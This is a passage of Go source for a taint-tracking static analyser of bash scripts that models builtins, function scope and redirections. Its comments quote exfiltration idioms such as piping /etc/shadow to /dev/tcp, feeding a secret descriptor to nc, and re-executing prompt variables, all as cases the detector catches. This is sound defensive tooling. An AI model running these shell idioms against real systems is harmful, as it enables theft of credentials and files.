		return pathSubscriptKeepsScalar(sub, known)
	}
	return false
}

// splitSubscript splits a `NAME[SUBSCRIPT]` assignment spelling — the form
// read, printf -v and mapfile take their target in — into the base name and
// the subscript text. A name without a subscript is its own base.
func splitSubscript(name string) (base, sub string) {
	if i := strings.IndexByte(name, '['); i >= 0 && strings.HasSuffix(name, "]") {
		return name[:i], name[i+1 : len(name)-1]
	}
	return name, ""
}

// unaliasState applies `unalias`. bash's `-a` removes every alias, and an
// operand the analysis cannot resolve may remove any of them — recorded so the
// next alias invocation degrades to ⊤ instead of trusting a body that may no
// longer be declared (Finding 78).
func (it *interp) unaliasState(argv []string) {
	for _, a := range argv {
		switch {
		case a == "-a" || a == "--all":
			it.state.Aliases = map[string]string{}
			return
		case a == "--" || strings.HasPrefix(a, "-"):
			continue
		case a == "":
			it.aliasOpaque = true
		default:
			delete(it.state.Aliases, a)
		}
	}
}

// hashState applies `hash`: bash memoises NAME → PATH, `-p filename` installs
// filename as the full pathname of NAME, `-d` forgets names, `-r` forgets every
// name and the listing forms change nothing. A binding whose path or name the
// analysis cannot resolve is recorded as unresolved, so a later invocation of
// the name degrades to ⊤ instead of binding the name's own knowledge-base row
// (Finding 76).
func (it *interp) hashState(argv []string) {
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		switch {
		case a == "-r":
			it.hashTable = map[string]string{}
			it.nonLocalResMutations++
		case a == "-l" || a == "-t" || a == "-v":
			return
		case a == "-d":
			for _, n := range argv[i+1:] {
				switch {
				case len(n) > 0 && n[0] == '-':
				case n == "":
					it.hashOpaque = true
					it.nonLocalResMutations++
					it.nonLocalOpaque++
				default:
					if _, ok := it.hashTable[n]; ok {
						delete(it.hashTable, n)
						it.nonLocalResMutations++
					}
				}
			}
			return
		case strings.HasPrefix(a, "-p"):
			path := strings.TrimPrefix(a, "-p")
			if path == "" {
				if i+1 >= len(argv) {
					it.hashOpaque = true
					it.nonLocalResMutations++
					it.nonLocalOpaque++
					return
				}
				i++
				path = argv[i]
			}
			if i+1 >= len(argv) {
				it.hashOpaque = true
				it.nonLocalResMutations++
				it.nonLocalOpaque++
				return
			}
			i++
			name := argv[i]
			if name == "" {
				// The name that was rebound is unknown: any later invocation
				// may run a different binary.
				it.hashOpaque = true
				it.nonLocalResMutations++
				it.nonLocalOpaque++
				continue
			}
			it.hashTable[name] = path
			it.nonLocalResMutations++
		case len(a) > 0 && a[0] == '-':
			// other flags (-a, -c, …) carry no binding of their own
		default:
			// A bare `hash NAME` re-memoises what NAME already resolves to
			// through PATH, which changes nothing the analysis knows.
		}
	}
}

// wordHasSubst reports whether a word contains a command or process substitution.
func wordHasSubst(w *Word) bool {
	if w == nil {
		return false
	}
	for _, p := range w.Parts {
		switch p.Kind {
		case PartCmdSubst, PartProcSubst:
			return true
		case PartDblQuoted:
			for _, ip := range p.Parts {
				if ip.Kind == PartCmdSubst || ip.Kind == PartProcSubst {
					return true
				}
			}
		}
	}
	return false
}

// arithmSpanHasSubstText reports whether an arithmetic node's raw source text
// carries a command-substitution or backtick token the parser folded into a
// literal. Arithmetic context expands its text before evaluating it, so such a
// substitution runs even though no substitution node was parsed (verified live:
// bash executes `$(touch …)` inside $(( … )) even single-quoted). Parsed
// CmdSubst nodes are masked — the ordinary subtree walk executes them — and a
// nested arithmetic expansion `$(( … ))` is skipped, because `$((` is
// arithmetic, not command substitution.
func (it *interp) arithmSpanHasSubstText(n syntax.Node) bool {
	if n == nil {
		return false
	}
	start, end := fromMvdanPos(n.Pos()), fromMvdanPos(n.End())
	if start.Offset < 0 || end.Offset > len(it.src) || end.Offset <= start.Offset {
		return false
	}
	buf := []byte(it.src[start.Offset:end.Offset])
	syntax.Walk(n, func(x syntax.Node) bool {
		cs, ok := x.(*syntax.CmdSubst)
		if !ok {
			return true
		}
		lo := int(cs.Pos().Offset()) - start.Offset
		hi := int(cs.End().Offset()) - start.Offset
		if lo < 0 {
			lo = 0
		}
		if hi > len(buf) {
			hi = len(buf)
		}
		for k := lo; k < hi; k++ {
			buf[k] = ' '
		}
		return false
	})
	for i := 0; i < len(buf); i++ {
		if buf[i] == '`' {
			return true
		}
		if buf[i] == '$' && i+1 < len(buf) && buf[i+1] == '(' {
			if i+2 < len(buf) && buf[i+2] == '(' {
				// A nested arithmetic expansion: skip its opener and continue.
				i += 2
				continue
			}
			return true
		}
	}
	return false
}

// assignBuiltinTarget applies a value-assigning builtin's write (read,
// printf -v, mapfile/readarray) to a `NAME[SUBSCRIPT]` target: the stored
// value, the resolution state and the leading PATH plant. A PATH scalar rebind
// — no subscript, `0`, `@`, `*` or a subscript the analysis cannot pin down —
// marks the base variable unknown and plants the shadow exactly like
// `read PATH` does; a statically >= 1 element write keeps the scalar and
// plants nothing (no-silent-miss).
func (it *interp) assignBuiltinTarget(name string, taint engine.Taint, pos Pos) {
	base, sub := splitSubscript(name)
	elementOnly := pathSubscriptKeepsScalar(sub, sub != "")
	it.state.SetUnknown(name, taint)
	if !elementOnly && base == "PATH" && base != name {
		// `read -r 'PATH[0]'` rebinds the scalar: $PATH is element 0.
		it.state.SetUnknown(base, taint)
	}
	it.resolutionAssign(base, elementOnly, false, false, "")
	if !elementOnly {
		it.pathPlantShadow(base, false, "", false, pos)
	}
}

// assigningBuiltinState applies the state component of the value-assigning
// builtins the generic emitter does not model. Each of them writes data into a
// variable exactly like an assignment, so leaving Σ untouched dropped the data's
// provenance one line before the egress that carries it (Finding 51).
func (it *interp) assigningBuiltinState(name string, argv []string, cmd *Command) {
	switch name {
	case "mapfile", "readarray":
		// The array operand (default MAPFILE) receives the lines read from
		// standard input, so it carries the input's provenance. The operand is
		// the positional word after every option AND option value: skipping only
		// the option letter named "1" for `mapfile -n 1 x` and left the real
		// array untainted (Finding 82).
		//
		// The array name may be a nameref's pointee or a subscripted BASH_CMDS
		// entry, and the fill is an assignment exactly like `read`'s: a PATH or
		// BASH_CMDS target therefore plants the resolution shadow too, so a
		// later command word degrades to ⊤ rather than resolving by name over a
		// search path the analysis cannot reconstruct (dx25, no-silent-miss).
		name := it.assignTarget(mapfileArrayName(argv))
		pos := Pos{}
		if cmd != nil {
			pos = cmd.Pos
		}
		it.assignBuiltinTarget(name, it.mapfileTaint(), pos)

	case "printf":
		// `printf -v NAME fmt args…` assigns the formatted text to NAME; the
		// glued spelling `-vNAME` assigns the same way (dx26).
		vnames := printfVNames(argv)
		for _, name := range vnames {
			// `printf -v NAME` assigns through a nameref to its pointee, so
			// the resolution-sensitive names see the referenced variable.
			name = it.assignTarget(name)
			if promptVars[name] && argvHasSubstText(argv) {
				// A prompt/trace variable assigned through printf re-executes
				// its stored substitution on the next traced command, exactly as
				// a direct assignment does (Finding 73).
				e := it.markTopEffect("prompt variable " + strconv.Quote(name) + " re-executes its value")
				pos := Pos{}
				if cmd != nil {
					pos = cmd.Pos
				}
				it.derive(e, engine.Atom{Kind: engine.AtomLiteral, Text: name, Loc: sourceLoc(pos, it.prog.File)})
			}
			// `printf -v PATH …` and `printf -v 'BASH_CMDS[ls]' …` plant the
			// resolution shadow like any assignment to those names does: the
			// search path / command hash is no longer statically known (dx25,
			// dx26). The helper selects the resolution-sensitive names and the
			// scalar-vs-element distinction itself.
			pos := Pos{}
			if cmd != nil {
				pos = cmd.Pos
			}
			it.assignBuiltinTarget(name, it.operandTaint(cmd), pos)
		}
		if len(vnames) > 0 {
			return
		}
	}
}

// mapfileTaint returns the provenance of the lines mapfile/readarray read from
// standard input: the input's taint, or untrusted when the input is not fed
// (the shell's inherited stdin).
func (it *interp) mapfileTaint() engine.Taint {
	if it.stdinTaint.IsBottom() {
		return engine.TaintOf(engine.TaintUntrusted)
	}
	return it.stdinTaint
}

// printfVNames extracts the variable names printf's -v option assigns to, in
// argument order. The separated (`-v NAME`) and glued (`-vNAME`) spellings
// both assign; with several -v options the last one wins in Σ, and every name
// is returned so the resolution wiring sees each (dx26).
func printfVNames(argv []string) []string {
	var out []string
	opts := true
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		if !opts {
			continue
		}
		switch {
		case a == "--":
			opts = false
		case a == "-v":
			if i+1 < len(argv) {
				out = append(out, strings.Trim(argv[i+1], `'"`))
				i++
			}
		case len(a) > 2 && strings.HasPrefix(a, "-v"):
			out = append(out, strings.Trim(a[2:], `'"`))
		case strings.HasPrefix(a, "-"):
			// another option of printf
		default:
			// the format word: everything after it is data
			opts = false
		}
	}
	return out
}

// argvHasSubstText reports whether any argument carries substitution syntax that
// the shell re-expands when the value is used as a format string.
func argvHasSubstText(args []string) bool {
	for _, a := range args {
		if strings.Contains(a, "$(") || strings.Contains(a, "`") || strings.Contains(a, "${") {
			return true
		}
	}
	return false
}

// operandTaint joins the provenance of every argument of an invocation: a builtin
// that copies its arguments into a variable (printf -v) hands that provenance on.
func (it *interp) operandTaint(cmd *Command) engine.Taint {
	t := engine.TaintBottom()
	if cmd == nil {
		return t
	}
	for _, a := range cmd.Args {
		if a != nil {
			t = t.Join(a.Taint)
		}
	}
	return t
}

// positionalState applies `set --` and `shift`, which rebind the positional
// parameters. They were modelled only inside a function body (to invalidate the
// parameters), so a top-level `set -- "$(cat …)"; curl -d "$1"` left $1 holding
// its previous, untainted value and the upload carried no provenance (Finding
// 61).
func (it *interp) positionalState(name string, argv []string, cmd *Command) {
	switch name {
	case "set":
		for i, a := range argv {
			if a != "--" {
				continue
			}
			for n := 1; n <= 9; n++ {
				it.state.Unset(strconv.Itoa(n))
			}
			all := engine.TaintBottom()
			for k, val := range argv[i+1:] {
				// Each word's provenance is what the assignment path would
				// record (the word's taint carries a credential read's label,
				// Finding 116), and a literal credential path is a secret.
				t := argTaint(cmd, i+1+k)
				if engine.SecretPath(val) {
					t = t.Join(engine.TaintOf(engine.TaintSecret))
				}
				it.state.SetKnown(strconv.Itoa(k+1), val, t)
				all = all.Join(t)
			}
			// "$@" expands to every word after `--`, so it carries all of
			// their provenance — not bottom (Finding 116).
			it.state.SetUnknown("@", all)
			it.state.SetUnknown("*", all)
			return
		}
	case "shift":
		// A shift discards leading parameters, so what each name now holds is no
		// longer statically known.
		n := 1
		if len(argv) > 0 {
			if v, err := strconv.Atoi(argv[0]); err == nil && v > 0 {
				n = v
			}
		}
		for i := 1; i <= 9; i++ {
			it.state.Unset(strconv.Itoa(i))
			if i+n <= 9 {
				it.state.SetUnknown(strconv.Itoa(i), engine.TaintOf(engine.TaintUntrusted))
			}
		}
		it.state.SetUnknown("@", engine.TaintOf(engine.TaintUntrusted))
		it.state.SetUnknown("*", engine.TaintOf(engine.TaintUntrusted))
	}
}

// argTaint returns the provenance of the k-th argument of an invocation, or
// untrusted when the argument is not available (an unknown or aggregated word).
func argTaint(cmd *Command, k int) engine.Taint {
	if cmd == nil || k < 0 || k >= len(cmd.Args) || cmd.Args[k] == nil {
		return engine.TaintOf(engine.TaintUntrusted)
	}
	return cmd.Args[k].Taint
}

// arithmAssignTaint applies the assignments an arithmetic command or a `let`
// clause performs: `((x=$(cmd)))` and `let 'x=$(cmd)'` assign the expansion's
// value to x, so x carries the substituted data's provenance. Without it the
// variable stayed untainted and the upload that reads it carried no secret
// (Finding 61).
func (it *interp) arithmAssignTaint(n syntax.Node) {
	if n == nil {
		return
	}
	var taint engine.Taint
	found := false
	join := func(t engine.Taint) {
		if !found {
			taint, found = t, true
			return
		}
		taint = taint.Join(t)
	}
	syntax.Walk(n, func(x syntax.Node) bool {
		switch v := x.(type) {
		case *syntax.CmdSubst:
			join(it.subst[v].taint)
			return false
		case *syntax.ProcSubst:
			join(it.subst[v].taint)
			return false
		}
		return true
	})
	if !found {
		return
	}
	syntax.Walk(n, func(x syntax.Node) bool {
		switch v := x.(type) {
		case *syntax.BinaryArithm:
			switch v.Op {
			case syntax.Assgn, syntax.AddAssgn, syntax.SubAssgn, syntax.MulAssgn,
				syntax.QuoAssgn, syntax.RemAssgn, syntax.AndAssgn, syntax.OrAssgn,
				syntax.XorAssgn, syntax.ShlAssgn, syntax.ShrAssgn:
			default:
				return true
			}
			name, ok := simpleName(v.X)
			if !ok {
				return true
			}
			it.state.SetUnknown(name, taint)
			return true
		case *syntax.Word:
			// `let "x=$(cmd)"`: the whole operand is one word whose text carries
			// the assignment (a quoted arithmetic expression is not parsed into
			// an assignment node).
			name, ok := assignNameOfText(wordText(v))
			if !ok {
				return true
			}
			it.state.SetUnknown(name, taint)
			return true
		}
		return true
	})
}

// assignNameOfText returns the variable name of a `NAME=…` text.
func assignNameOfText(s string) (string, bool) {
	i := strings.IndexByte(s, '=')
	if i <= 0 {
		return "", false
	}
	name := s[:i]
	for j := 0; j < len(name); j++ {
		c := name[j]
		switch {
		case c == '_', c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z':
		case c >= '0' && c <= '9' && j > 0:
		default:
			return "", false
		}
	}
	return name, true
}

// simpleName returns the variable name a bare (non-subscripted) arithmetic
// operand names.
func simpleName(e syntax.ArithmExpr) (string, bool) {
	w := arithmWord(e)
	if w == nil || len(w.Parts) != 1 {
		return "", false
	}
	lit, ok := w.Parts[0].(*syntax.Lit)
	if !ok {
		return "", false
	}
	return lit.Value, true
}

// promptVars are the variables bash expands as prompts before printing or
// tracing a command; the expansion performs the command substitutions stored in
// their value. An assignment to one of them is therefore a code sink, not an
// environment write (Finding 73). The set is deliberately a constant: whether
// tracing is on cannot be bounded statically (a sourced file, BASH_ENV or a
// later `set -x` may enable it).
var promptVars = map[string]bool{
	"PS0": true, "PS1": true, "PS2": true, "PS3": true, "PS4": true,
	"PROMPT_COMMAND": true,
}

// valueReexecutes reports whether a value word re-executes code when the shell
// expands it as a prompt (or as a command language via @P). A prompt variable is
// re-expanded on every traced command, so even a single-quoted body — whose
// text is a literal `$(…)` — runs its substitution (Finding 73).
func valueReexecutes(w *syntax.Word) bool {
	if w == nil {
		return false
	}
	found := false
	syntax.Walk(w, func(n syntax.Node) bool {
		if found {
			return false
		}
		switch n.(type) {
		case *syntax.CmdSubst, *syntax.ProcSubst:
			found = true
			return false
		}
		return true
	})
	if found {
		return true
	}
	return wordHasSubstText(w)
}

// wordHasSubstText reports whether a word's text contains substitution syntax
// ($(…), `…`) or a parameter expansion — the sequences the shell re-expands when
// it treats the text as a format string.
func wordHasSubstText(w *syntax.Word) bool {
	t := wordText(w)
	return strings.Contains(t, "$(") || strings.Contains(t, "`") || strings.Contains(t, "${") ||
		strings.Contains(t, "$((")
}

// wordText concatenates the literal text of a word's parts, including the text
// of quoted parts (whose content is literal to the parser but still expanded by
// a prompt re-scan).
func wordText(w *syntax.Word) string {
	if w == nil {
		return ""
	}
	var b strings.Builder
	var walk func(parts []syntax.WordPart)
	walk = func(parts []syntax.WordPart) {
		for _, p := range parts {
			switch p := p.(type) {
			case *syntax.Lit:
				b.WriteString(p.Value)
			case *syntax.SglQuoted:
				b.WriteString(p.Value)
			case *syntax.DblQuoted:
				walk(p.Parts)
			}
		}
	}
	walk(w.Parts)
	return b.String()
}

// callFunc executes a function body. bash functions share the caller's variable
// scope — only the positional parameters are local to the call — so the body is
// executed against the caller's Σ and the state changes it performs persist.
func (it *interp) callFunc(fd *syntax.FuncDecl, argv []string, cmd *Command) {
	if fd == nil || fd.Name == nil {
		return
	}
	name := fd.Name.Value
	if it.depth >= maxFuncDepth {
		it.markTopEffect("function recursion limit reached at " + strconv.Quote(name))
		return
	}
	positional := []string{"0", "#", "@", "*", "1", "2", "3", "4", "5", "6", "7", "8", "9"}
	savedPos := make(map[string]*Var, len(positional))
	for _, n := range positional {
		savedPos[n] = it.state.Vars[n]
	}
	// `local NAME=…` binds body-local: the caller's variable survives the call
	// (`f() { local x=ls; }; f; $x` still sees the caller's binding — dx25).
	// Local declarations take effect in execution order, not from a whole-body
	// pre-scan: the frame starts empty and each executed `local`/`declare`/
	// `typeset` snapshots the binding it shadows and marks the name local from
	// that point on, so an assignment before `local` stays global (bash:
	// `f(){ x=inner; local x=2; }; f` leaves inner in the caller).
	it.pushLocalScope()
	// Resolution state is part of the call's dynamic scope too: a
	// `local PATH=…` (or `local BASH_CMDS=…`) changes name lookup inside the
	// body but dies with the local binding. Save the state and restore it on
	// return only when the body performed no non-local resolution mutation — a
	// plain `PATH=` or `hash -p` persists in bash and must stay.
	savedResolution := it.saveResolutionScope()
	savedResGen := it.nonLocalResMutations
	savedOpaqueGen := it.nonLocalOpaque
	defer func() {
		it.restoreVars(it.popLocalScope())
		if it.nonLocalResMutations == savedResGen {
			it.restoreResolutionScope(savedResolution)
		} else if !savedResolution.opaque && it.nonLocalOpaque == savedOpaqueGen {
			// The call made persistent resolution-table changes but the only
			// opacity marker came from a local declaration: keep the table and
			// undo the local marker.
			it.hashOpaque = false
			it.hashOpaqueWhy = ""
		}
	}()
	it.depth++
	it.state.SetKnown("0", name, engine.TaintBottom())
	it.state.SetKnown("#", strconv.Itoa(len(argv)), engine.TaintBottom())
	// The caller has already expanded each argument, provenance included: the
	// callee's positional parameters must carry it, or a credential passed to a
	// helper function is uploaded untainted (Finding 61).
	argJoin := engine.TaintBottom()
	if cmd != nil {
		for _, a := range cmd.Args {
			if a != nil {
				argJoin = argJoin.Join(a.Taint)
			}
		}
	}
	if len(argv) > 1 {
		// "$@"/"$*" expand to N separate words; joining them into one field
		// would mis-target the arguments, so keep them unknown.
		it.state.SetUnknown("@", argJoin)
		it.state.SetUnknown("*", argJoin)
	} else {
		it.state.SetKnown("@", strings.Join(argv, " "), argJoin)
		it.state.SetKnown("*", strings.Join(argv, " "), argJoin)
	}
	for i, a := range argv {
		it.state.SetKnown(strconv.Itoa(i+1), a, argTaint(cmd, i))
	}
	// A body containing shift / set -- rebinds the positional parameters; that
	// is not modelled, so invalidate them so reads degrade to ⊤ instead of
	// keeping a stale argument.
	if funcRebindsPositional(fd) {
		for i := 1; i <= 9; i++ {
			it.state.Unset(strconv.Itoa(i))
		}
		it.state.SetUnknown("@", engine.TaintBottom())
		it.state.SetUnknown("*", engine.TaintBottom())
	}
	if fd.Body != nil {
		it.execStmt(fd.Body)
	}
	it.depth--
	for _, n := range positional {
		if v := savedPos[n]; v != nil {
			it.state.Vars[n] = v
		} else {
			delete(it.state.Vars, n)
		}
	}
	if it.ctl == ctlReturn {
		it.ctl = ctlNone
	}
}

// funcRebindsPositional reports whether a function body contains a shift or a
// `set --` that rebinds the positional parameters.
func funcRebindsPositional(fd *syntax.FuncDecl) bool {
	if fd == nil || fd.Body == nil {
		return false
	}
	found := false
	syntax.Walk(fd.Body, func(n syntax.Node) bool {
		if found {
			return false
		}
		ce, ok := n.(*syntax.CallExpr)
		if !ok || len(ce.Args) == 0 {
			return true
		}
		lit, ok := firstLit(ce.Args[0])
		if !ok {
			return true
		}
		switch lit {
		case "shift":
			found = true
			return false
		case "set":
			// `set -- a b` rebinds; `set -e` does not.
			for _, w := range ce.Args[1:] {
				if v, ok := firstLit(w); ok && v == "--" {
					found = true
					return false
				}
			}
		}
		return true
	})
	return found
}

// firstLit returns the literal text of a word made up of a single unquoted
// literal part.
func firstLit(w *syntax.Word) (string, bool) {
	if w == nil || len(w.Parts) != 1 {
		return "", false
	}
	lit, ok := w.Parts[0].(*syntax.Lit)
	if !ok {
		return "", false
	}
	return lit.Value, true
}

// ===========================================================================
// Redirections
// ===========================================================================

func (it *interp) redir(r *syntax.Redirect) {
	if r == nil {
		return
	}
	it.step()
	switch r.Op {
	case syntax.RdrOut, syntax.AppOut, syntax.ClbOut, syntax.RdrAll, syntax.AppAll:
		it.redirectTarget(r, false, true)
	case syntax.RdrIn:
		it.redirectTarget(r, true, true)
	case syntax.RdrInOut:
		// <> reads and writes the same file: one redirection, so only its
		// first walk records it (a genuine second `> a` still records).
		it.redirectTarget(r, true, true)
		it.redirectTarget(r, false, false)
	case syntax.DplOut, syntax.DplIn:
		it.emit(engine.KindStdio, engine.ScopeBottom(), engine.ModeDirect, engine.CertaintyCertain, engine.TaintBottom(), it.redirectAtom(fromMvdanPos(r.Pos()), r.Op.String()))
		// A stream dupe's operand is the fd it duplicates (2>&1): record it as
		// the resolved target text; a non-numeric operand is a file
		// redirection, recorded by redirectTarget below.
		if r.Word != nil && isFdWord(r.Word) {
			if fd, ok := literalOf(r.Word); ok {
				it.recordRedir(redirOp(r), fd, true)
				// `>&3` on a descriptor an earlier `exec 3<>/dev/tcp/…` bound to
				// a socket is a network egress, not a stream dupe: report it as
				// the sink it is (Finding 23).
				if r.Op == syntax.DplOut {
					if endpoint, isSocket := it.socketFD[fd]; isSocket {
						target := engine.ScopeTop()
						if engine.HostShapedLenient(endpoint) {
							target = engine.ScopeOf(endpoint)
						}
						it.emit(engine.KindNetEgress, target, engine.ModeDirect, engine.CertaintyCertain,
							engine.TaintBottom(), it.redirectAtom(fromMvdanPos(r.Pos()), endpoint))
						it.queueEgress(len(it.effs) - 1)
					}
				}
				// `<&N` feeds the command from a descriptor whose data source the
				// analysis does not track. Degrading it to bottom-tainted stdin
				// dropped every exfiltration pair for `exec 3< SECRET; nc h <&3`,
				// so the input side is treated as secret-bearing, the same
				// conservative direction `read` takes (Finding 58).
				if r.Op == syntax.DplIn && fd != "" && fd != "0" && fd != "-" {
					it.stdinTaint = it.stdinTaint.Join(engine.TaintOf(engine.TaintSecret))
					it.stdinFed = true
				}
			}
		}
		// `>&word` / `<&word` with a non-numeric operand is bash's synonym for
		// `&>word` / `&<word`: a file redirection, not a stream dupe, so its
		// filesystem effect must be reported.
		if r.Word != nil && !isFdWord(r.Word) {
			// The operand may name a coprocess's stdin pipe (`>&${CURL[1]}`):
			// what the statement writes there is what the coprocess body sends,
			// so the body's egress effects become this statement's sinks
			// (Finding 95).
			if r.Op == syntax.DplOut {
				it.queueCoprocEgress(wordRawText(r.Word))
			}
			it.redirectTarget(r, r.Op == syntax.DplIn, true)
		}
	case syntax.Hdoc, syntax.DashHdoc:
		it.heredoc(r.Hdoc)
		it.recordRedir(redirOp(r), "", true)
	case syntax.WordHdoc:
		// A here-string feeds its expanded word to the command's standard input:
		// record that provenance, or a credential substituted into it reaches
		// the sink untainted (Finding 58). A credential-shaped environment
		// variable expanded in the word is reported as an environment read and
		// its label joined, exactly as an argument word's is (Finding 89).
		val, known, content := it.expandLiteral(r.Word)
		content = content.Join(it.envCredentialTaint(r.Word))
		it.credentialEnvReads(nil, []*syntax.Word{r.Word})
		if w := wordLiteralText(r.Word); engine.SecretPath(w) {
			content = content.Join(engine.TaintOf(engine.TaintSecret))
		}
		it.stdinTaint = it.stdinTaint.Join(content)
		// An empty here-string feeds nothing, so it is not a data feed.
		if !known || val != "" {
			it.stdinFed = true
		}
		if known {
			// The text is the command's whole input: a stdin-operand consumer
			// (tftp's command stream, xargs items) reads these words.
			it.stdin, it.stdinKnown = val, true
		}
		it.emit(engine.KindStdio, engine.ScopeBottom(), engine.ModeDirect, engine.CertaintyCertain, engine.TaintBottom(), it.redirectAtom(fromMvdanPos(r.Pos()), r.Op.String()))
		it.recordRedir(redirOp(r), "", true)
	default:
		it.emit(engine.KindStdio, engine.ScopeBottom(), engine.ModeDirect, engine.CertaintyCertain, engine.TaintBottom(), it.redirectAtom(fromMvdanPos(r.Pos()), r.Op.String()))
		it.recordRedir(redirOp(r), "", true)
	}
}

// recordRedir appends one resolved redirection to the current statement's
// accumulation. The <> operator records once (its second walk is passed
// record=false), so two distinct-but-identical redirections of a statement
// (cmd > a > a) both survive.
func (it *interp) recordRedir(op, target string, known bool) {
	it.stmtRedirs = append(it.stmtRedirs, ExecRedirect{Op: op, Target: target, Known: known})
}

// queueEgress remembers a socket redirection whose payload provenance is only
// known once the command writing into it has been analysed.
func (it *interp) queueEgress(index int) {
	it.pendingEgress = append(it.pendingEgress, index)
}

// applyEgressTaint joins the statement's output provenance onto the socket
// redirections it opened: `/dev/tcp`/`/dev/udp` carry what the command writes to
// standard output, so the sink is as tainted as the data it transports. Without
// this the egress of `cat /etc/shadow > /dev/tcp/h/p` was bottom-tainted and no
// exfiltration pair formed, while the pipeline twin paired (Finding 23).
func (it *interp) applyEgressTaint() {
	if len(it.pendingEgress) == 0 {
		return
	}
	payload := it.stdoutTaint.Join(it.stdinTaint)
	for _, i := range it.pendingEgress {
		if i < 0 || i >= len(it.effs) {
			continue
		}
		if it.effs[i].Kind != engine.KindNetEgress {
			continue
		}
		it.effs[i].Taint = it.effs[i].Taint.Join(payload)
	}
	it.pendingEgress = nil
}

// redirOp renders a redirection operator together with its file-descriptor
// prefix when one is present (2>>, 2>&1), so the per-command view distinguishes
// which stream the redirection targets.
func redirOp(r *syntax.Redirect) string {
	if r.N != nil {
		return r.N.Value + r.Op.String()
	}
	return r.Op.String()
}

// nullRedirectTarget reports whether the redirection target text is the null
// device, or a brace-alternative word whose every alternative is the null
// device or empty (`{,/dev/null}`): writing there discards the bytes (dx-A7).
func nullRedirectTarget(val string) bool {
	if val == "/dev/null" {
		return true
	}
	alts := braceAlternatives(val)
	if alts == nil {
		return false
	}
	for _, a := range alts {
		if a != "" && a != "/dev/null" {
			return false
		}
	}
	return true
}

// redirectTarget emits the effect of a file redirection, recognizing the bash
// /dev/tcp and /dev/udp pseudo-files as network effects. It also records the
// resolved redirection (operator plus expanded target text) on the statement's
// accumulation, for the report's per-command view; record is false on the
// second walk of a <> so a single redirection is recorded once.
func (it *interp) redirectTarget(r *syntax.Redirect, reading, record bool) {
	w := r.Word
	val, known, taint := it.expandLiteral(w)
	if host, port, isTCP, ok := devNet(val); ok {
		kind := engine.KindNetEgress
		if reading {
			kind = engine.KindNetIngress
		}
		// The /dev/tcp construct is an explicit socket: the host token's role
		// as a destination is declared by the construct itself, so a bare
		// single-label name passes the host grammar. A known-but-unaddressable
		// token widens to ⊤ (the unresolved egress) rather than being dropped
		// — the safe side is not weakened — and an unexpanded word was already
		// ⊤. A missing port is stripped, so the target is the clean host.
		targetText := host
		if port != "" {
			targetText = host + ":" + port
		}
		if record {
			it.recordRedir(redirOp(r), targetText, known)
		}
		target := engine.ScopeTop()
		if known && engine.HostShapedLenient(host) {
			target = engine.ScopeOf(targetText)
		}
		it.emit(kind, target, engine.ModeDirect, engine.CertaintyCertain, taint, it.redirectAtom(fromMvdanPos(w.Pos()), targetText))
		// The socket carries the command's own output, whose provenance is only
		// known after the command is bound: remember the effect so the taint can
		// be joined at the end of the statement (Finding 23).
		if kind == engine.KindNetEgress {
			it.queueEgress(len(it.effs) - 1)
			// `exec 3<>/dev/tcp/h/p` binds descriptor 3 to the socket, so a later
			// `>&3` writes to it: remember the endpoint.
			if r.N != nil && r.N.Value != "" {
				if it.socketFD == nil {
					it.socketFD = map[string]string{}
				}
				it.socketFD[r.N.Value] = targetText
			}
			// A bare `exec > /dev/tcp/h/p` (fd 1 or 2, or any N) binds the
			// shell's own descriptor: every later command inherits it, so
			// the destination outlives the statement (Finding 79).
			it.recordFDestination(r, kind, len(it.effs)-1, "")
		}
		_ = isTCP
		it.emit(engine.KindIPC, engine.ScopeBottom(), engine.ModeAmbient, engine.CertaintyLikely, taint, it.redirectAtom(fromMvdanPos(w.Pos()), targetText))
		return
	}
	if record {
		it.recordRedir(redirOp(r), val, known)
	}
	// A redirection into the null device writes nothing the report tracks, and
	// a brace-alternative target whose every alternative is the null device or
	// empty (`>{,/dev/null}`) resolves to the same: the silencer is a read-side
	// sink, not a filesystem write (dx-A7).
	if !reading && known && nullRedirectTarget(val) {
		return
	}
	kind := engine.KindFSWrite
	if reading {
		kind = engine.KindFSRead
	}
	// A read through a descriptor alias (/dev/fd/N, /proc/self/fd/N,
	// /dev/stdin, …) is a read of the file an `exec N<FILE` bound that
	// descriptor to, so it resolves to the file and its secret label
	// (Finding 94).
	resolved := val
	if reading {
		if file, ok := it.fdAliasPath(val); ok {
			resolved, known = file, true
		}
	}
	target := engine.ScopeBottom()
	switch {
	case !known:
		// A dynamic redirection target degrades to ⊤ — unless it is a process
		// substitution, whose read is the body's own effect (already emitted)
		// and whose content provenance is the body's: widening the read to ⊤
		// absorbed the concrete credential read and dropped the pair (Finding
		// 59) — or every dynamic part of the word is numeric-class
		// (out-$?.log), in which case the write/read is confined to the literal
		// directory named before the numeric part.
		switch {
		case reading && isProcSubstWord(w):
			// The body's own FSRead already reports the read; a bottom-scoped
			// second read here would only dilute the report.
			target = engine.ScopeBottom()
		default:
			if dir, ok := it.numericConfinedDir(w); ok {
				target = engine.ScopeOf(dir)
			} else {
				target = engine.ScopeTop()
			}
		}
	case val != "":
		target = engine.ScopeOf(resolved)
	}
	if reading {
		// `cmd < file` feeds the file's content to the command's standard
		// input: record its provenance so an egress fed only by the
		// redirection is still seen to carry the data out.
		content := taint
		if engine.SecretPath(resolved) {
			content = content.Join(engine.TaintOf(engine.TaintSecret))
		}
		it.stdinTaint = it.stdinTaint.Join(content)
		// A dynamic source or a real file is a data feed; /dev/null and an empty
		// target are not.
		switch {
		case isProcSubstWord(w), !known:
			it.stdinFed = true
		default:
			it.stdinFed = val != "" && val != "/dev/null"
		}
		// A bare `exec N<FILE` binds the descriptor for the rest of the
		// program: remember the file so /dev/fd/N resolves to it (Finding 94).
		if it.persistFD && known && resolved != "" {
			it.fdBoundFile(redirFD(r, reading), resolved)
		}
	}
	if isProcSubstWord(w) && reading {
		// The body's own FSRead already reports the read; emitting a second,
		// bottom-scoped one here would only dilute the report.
		return
	}
	it.emit(kind, target, engine.ModeDirect, engine.CertaintyCertain, taint, it.redirectAtom(fromMvdanPos(w.Pos()), val))
	if !reading {
		it.recordFDestination(r, kind, len(it.effs)-1, resolved)
	}
}

// redirFD returns the descriptor a redirection applies to: the explicit
// prefix (3<), else 0 for an input and 1 for an output redirection.
func redirFD(r *syntax.Redirect, reading bool) string {
	if r.N != nil && r.N.Value != "" {
		return r.N.Value
	}
	if reading {
		return "0"
	}
	return "1"
}

